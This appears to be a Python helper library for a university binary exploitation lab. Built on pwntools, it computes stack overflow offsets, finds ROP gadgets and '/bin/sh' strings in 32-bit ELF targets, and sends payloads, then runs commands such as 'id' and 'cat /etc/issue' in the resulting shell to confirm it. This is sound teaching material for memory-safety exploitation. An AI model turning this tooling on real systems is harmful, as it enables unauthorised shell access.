#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A 公共工具库

提供三件事：
  1. buf_to_ebp()      —— 从反汇编里"量"出缓冲区首地址到 saved ebp 的距离，
                          不依赖人肉数偏移，换编译器/优化级别也不会错。
  2. prev_before_call()—— 找到 `call xxx` 前那条负责布置参数的指令地址，
                          用于"跳进函数中间只执行一次 system(...)"的技巧。
  3. ljust / 演示输出   —— 让每次运行都打印一份可复现的文本记录，便于写报告。

设计原则：所有地址都从 ELF 的真实内容推导，脚本里不出现"魔法数字"。
"""
import os
import re
import sys

from pwn import *           # noqa: F401,F403
from capstone import Cs, CS_ARCH_X86, CS_MODE_32

context.update(arch="i386", os="linux", endian="little")

HERE = os.path.dirname(os.path.abspath(__file__))
TARGETS = os.path.normpath(os.path.join(HERE, "..", "targets"))


# --------------------------------------------------------------------------
# 1. 反汇编辅助
# --------------------------------------------------------------------------
def disas_func(elf, func, maxlen=0x600):
    """反汇编 func 开头的指令，遇到 ret 停止。"""
    md = Cs(CS_ARCH_X86, CS_MODE_32)
    start = elf.symbols[func]
    code = elf.read(start, maxlen)
    insns = []
    for ins in md.disasm(code, start):
        insns.append(ins)
        if ins.mnemonic == "ret":
            break
    return insns


def _call_target(ins):
    try:
        return int(ins.op_str, 16)
    except (ValueError, TypeError):
        return None


def _resolve(elf, callee):
    """callee 可能是 PLT 表项（动态链接），也可能是直接符号（静态链接）。"""
    addr = elf.plt.get(callee)
    if addr:
        return addr
    return elf.symbols.get(callee)


def find_call_site(elf, func, callee):
    """在 func 里找到 call callee 的位置，返回 (指令下标, 指令列表)。"""
    target = _resolve(elf, callee)
    if target is None:
        raise RuntimeError(f"符号 {callee} 不存在")
    insns = disas_func(elf, func)
    for i, ins in enumerate(insns):
        if ins.mnemonic == "call" and _call_target(ins) == target:
            return i, insns
    raise RuntimeError(f"{func} 中没有找到 call {callee}")


def buf_to_ebp(elf, func, callee, n=10):
    """
    缓冲区首地址 -> saved ebp 的字节距离。

    原理：-O0 下 gcc 一定用 [ebp - N] 这种"相对 ebp"的方式取局部数组地址，
    只要在这个 callee 的调用点之前找到最近的一条 `lea reg, [ebp - N]`，
    N 就是缓冲区到 ebp 的距离。
    """
    i, insns = find_call_site(elf, func, callee)
    for j in range(i - 1, max(i - 1 - n, -1), -1):
        ins = insns[j]
        m = re.search(r"\[ebp\s*-\s*(0x[0-9a-fA-F]+|\d+)\]", ins.op_str)
        if ins.mnemonic in ("lea", "mov", "add") and m:
            return int(m.group(1), 0)
    raise RuntimeError(f"{func} 中 {callee} 调用点前找不到 ebp 相对寻址")


def pad(elf, func, callee):
    """覆盖到 saved ebp 需要的填充长度；再加 4 就是返回地址的位置。"""
    return buf_to_ebp(elf, func, callee)


def prev_before_call(elf, func, callee):
    """
    `call callee` 前一条指令的地址。

    跳到这里 = 跳过函数序言，只执行"布置参数 + 调用"，正是 ret2text /
    ret2libc1 里把现成的 system("/bin/sh") 当成 gadget 用的办法。
    """
    i, insns = find_call_site(elf, func, callee)
    if i == 0:
        raise RuntimeError("call 前没有指令")
    return insns[i - 1].address


def find_gadgets(elf, want=("pop ebx", "ret")):
    """在 ELF 里找一个 gadget，返回地址；找不到返回 None。"""
    try:
        g = ROP(elf).find_gadget(list(want))
        return g.address
    except Exception:
        return None


def scan_bytes(elf, pattern):
    """
    不依赖 ROPgadget 的语义过滤，直接在可执行段的机器码里扫字节。
    gadget 本质就是"从某条指令中间开始解释"的字节序列，
    当 ROPgadget 的语义数据库里没有干净条目时，这是最可靠的兜底。
    """
    for seg in elf.segments:
        if seg.header.p_type != "PT_LOAD" or not (seg.header.p_flags & 1):
            continue
        data = elf.read(seg.header.p_vaddr, seg.header.p_memsz)
        i = data.find(pattern)
        if i >= 0:
            return seg.header.p_vaddr + i
    return None


def find_cstr(elf, needle):
    """
    查找"以 NUL 结尾"的完整字符串，找不到返回 None。

    为什么不直接用 elf.search(b"/bin/sh")：
    提示语里也可能出现 "/bin/sh" 这个子串（例如
    "No system(), no /bin/sh. You have to leak libc first."）。
    search 会先命中提示语里的那 7 个字节，拿到的地址指向
    "/bin/sh. You have to leak..." 这一串文字 ——
    送给 execve 就成了"一个叫这名字的文件"，返回 ENOENT。
    要求后面紧跟 \\x00 才能保证拿到的是真正的字符串常量。
    """
    for addr in elf.search(needle + b"\x00"):
        return addr
    return None


# 允许出现在 gadget 中间的"无副作用"指令
SAFE_MNEMONICS = ("nop", "push", "pop", "inc", "dec", "mov", "lea",
                  "test", "and", "or", "xor", "add", "sub", "cmp",
                  "cdq", "cwd", "xchg")


def find_safe_gadget(elf, pattern, maxins=6):
    """
    从 pattern 起始字节处反汇编，若在 maxins 条指令内遇到 ret 且
    中间指令都不写内存、不跳转，则认为是一个可用的"安全 gadget"。
    返回 [(地址, [指令...]), ...]
    """
    md = Cs(CS_ARCH_X86, CS_MODE_32)
    out = []
    for seg in elf.segments:
        if seg.header.p_type != "PT_LOAD" or not (seg.header.p_flags & 1):
            continue
        base = seg.header.p_vaddr
        data = elf.read(base, seg.header.p_memsz)
        start = 0
        while True:
            i = data.find(pattern, start)
            if i < 0:
                break
            start = i + 1
            insns, ok = [], False
            for ins in md.disasm(data[i:i + 40], base + i):
                insns.append(ins)
                if ins.mnemonic == "ret":
                    ok = True
                    break
                if len(insns) > maxins:
                    break
                if ins.mnemonic not in SAFE_MNEMONICS:
                    break
                if "[" in ins.op_str and ins.mnemonic != "lea":
                    break          # 有内存操作数 => 可能写内存，判为不安全
            if ok:
                out.append((base + i, insns))
    return out


def pop_edx_variants(elf, forbid_byte=0x0A):
    """
    找 `pop edx` 开头、地址里不含 forbid_byte、且后续只做 pop/xor/mov/nop
    的 gadget。返回 [(地址, 需要额外压入的 dword 个数, 文本说明), ...]

    forbid_byte=0x0a 的理由：payload 经 gets 输入，0x0a 会被当成换行截断。
    """
    res = []
    for addr, insns in find_safe_gadget(elf, b"\x5a"):
        if insns[0].mnemonic != "pop" or insns[0].op_str != "edx":
            continue
        if forbid_byte is not None and forbid_byte in addr.to_bytes(4, "little"):
            continue
        npop, ok = 1, True
        for ins in insns[1:-1]:
            if ins.mnemonic == "pop":
                npop += 1
            elif ins.mnemonic in ("xor", "mov", "nop") and "edx" not in ins.op_str:
                continue
            else:
                ok = False
                break
        if ok:
            txt = " ; ".join(f"{i.mnemonic} {i.op_str}".strip() for i in insns)
            res.append((addr, npop, txt))
    return res


def first_pop_ret(elf, prefer=("ebx", "ebp", "edi", "esi", "eax", "ecx", "edx")):
    """找任意一条 `pop r; ret`，用于栈平衡（gets 返回后弹掉多余的一个 dword）。"""
    for r in prefer:
        a = find_gadgets(elf, (f"pop {r}", "ret"))
        if a is not None:
            return a, f"pop {r}; ret"
    for a in ("add esp, 4; ret", "add esp, 0x4; ret"):
        g = find_gadgets(elf, (a,))
        if g is not None:
            return g, a
    return None, None


# --------------------------------------------------------------------------
# 2. 统一的演示 / 记录输出
# --------------------------------------------------------------------------
def hx(x):
    return f"0x{x:08x}"


def banner(text):
    print()
    print("=" * 68)
    print(text)
    print("=" * 68)


def deliver(io, payload, cmd=b"echo === PWNED ===; id; pwd; cat /etc/issue"):
    """
    发送 payload，然后验证拿到的到底是不是 shell：
    往"shell"里发几条命令，把回显抓回来打印（这就是报告里的运行结果）。
    """
    assert b"\n" not in payload, "payload 中含 0x0a，会被 gets/read 截断"
    io.send(payload + b"\n")
    time.sleep(0.3)
    io.sendline(cmd)
    time.sleep(0.5)
    out = io.recvrepeat(2.0)
    try:
        text = out.decode("utf-8", "replace")
    except Exception:
        text = repr(out)
    print(text)
    return out


def interactive_or_exit(io, argv):
    """带 --shell 就交给人工交互，否则抓完回显直接退出。"""
    if "--shell" in argv:
        io.interactive()
    else:
        io.close()


def target(name):
    return os.path.join(TARGETS, name)
